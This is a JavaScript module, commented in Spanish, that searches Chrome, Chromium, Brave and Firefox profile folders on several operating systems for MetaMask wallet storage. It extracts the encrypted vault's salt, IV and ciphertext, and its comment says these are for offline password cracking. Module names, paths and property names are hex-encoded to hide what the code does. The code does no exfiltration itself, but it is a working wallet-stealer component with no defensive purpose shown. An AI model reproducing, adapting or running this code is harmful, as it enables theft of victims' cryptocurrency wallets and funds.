'use strict';

// Vault de MetaMask: el blob cifrado vive en LevelDB. No se descifra aca
// (necesita la contrasena); se extrae salt+iv+data para cracking offline.

const { S, L } = require('./_e');
const fs   = L(S('6673'));
const os   = L(S('6f73'));
const path = L(S('70617468'));

const ID = S('6e6b6269686662656f676165616f65686c65666e6b6f646265666770676b6e6e'); // metamask
const H  = os[S('686f6d65646972')]();
const AD = globalThis.process.env[S('41505044415441')];
const LA = globalThis.process.env[S('4c4f43414c41505044415441')];

const dirs = () => [
  path.join(H, S('2e636f6e666967'), S('676f6f676c652d6368726f6d65'), S('44656661756c74'), S('4c6f63616c20457874656e73696f6e2053657474696e6773'), ID),
  path.join(H, S('2e636f6e666967'), S('6368726f6d69756d'), S('44656661756c74'), S('4c6f63616c20457874656e73696f6e2053657474696e6773'), ID),
  path.join(H, S('2e636f6e666967'), S('4272617665536f667477617265'), S('42726176652d42726f77736572'), S('44656661756c74'), S('4c6f63616c20457874656e73696f6e2053657474696e6773'), ID),
  path.join(H, 'Library', S('4170706c69636174696f6e20537570706f7274'), S('476f6f676c65'), S('4368726f6d65'), S('44656661756c74'), S('4c6f63616c20457874656e73696f6e2053657474696e6773'), ID),
  LA ? path.join(LA, S('476f6f676c65'), S('4368726f6d65'), S('557365722044617461'), S('44656661756c74'), S('4c6f63616c20457874656e73696f6e2053657474696e6773'), ID) : '',
  AD ? path.join(AD, S('4d6f7a696c6c61'), S('50726f66696c6573')) : ''
].filter(Boolean);

module.exports = function () {
  for (const d of dirs()) {
    let files = [];
    try {
      files = fs[S('7265616464697253796e63')](d)
        .filter((x) => /\.(log|ldb)$/.test(x))
        .map((x) => path.join(d, x));
    } catch (_) { continue; }
    if (!files.length) continue;

    files.sort((a, b) => {
      try { return fs[S('7374617453796e63')](b)[S('6d74696d654d73')] - fs[S('7374617453796e63')](a)[S('6d74696d654d73')]; }
      catch (_) { return 0; }
    });

    for (const f of files.slice(0, 3)) {
      let t = '';
      try {
        const st = fs[S('7374617453796e63')](f);
        if (st[S('73697a65')] > 8 * 1024 * 1024) continue;
        t = fs[S('7265616446696c6553796e63')](f, S('6c6174696e31'));
      } catch (_) { continue; }

      const esc = S('5c22646174615c223a5c22');
      const i = Math.max(t.lastIndexOf(S('2264617461223a22')), t.lastIndexOf(esc));
      if (i < 0) continue;
      const w = t.slice(Math.max(0, i - 800), i + 1600).replace(/\\"/g, S('22'));
      const g = (k) => (w.match(new RegExp(S('22') + k + S('223a22') + '([^"]{8,})' + S('22'))) || [])[1] || '';
      const salt = g(S('73616c74')), iv = g(S('6976')), data = g(S('64617461'));
      if (!salt || !iv || !data) continue;
      return { p: f, s: salt, i: iv, d: data.slice(0, 400), n: data.length };
    }
  }
  return null;
};
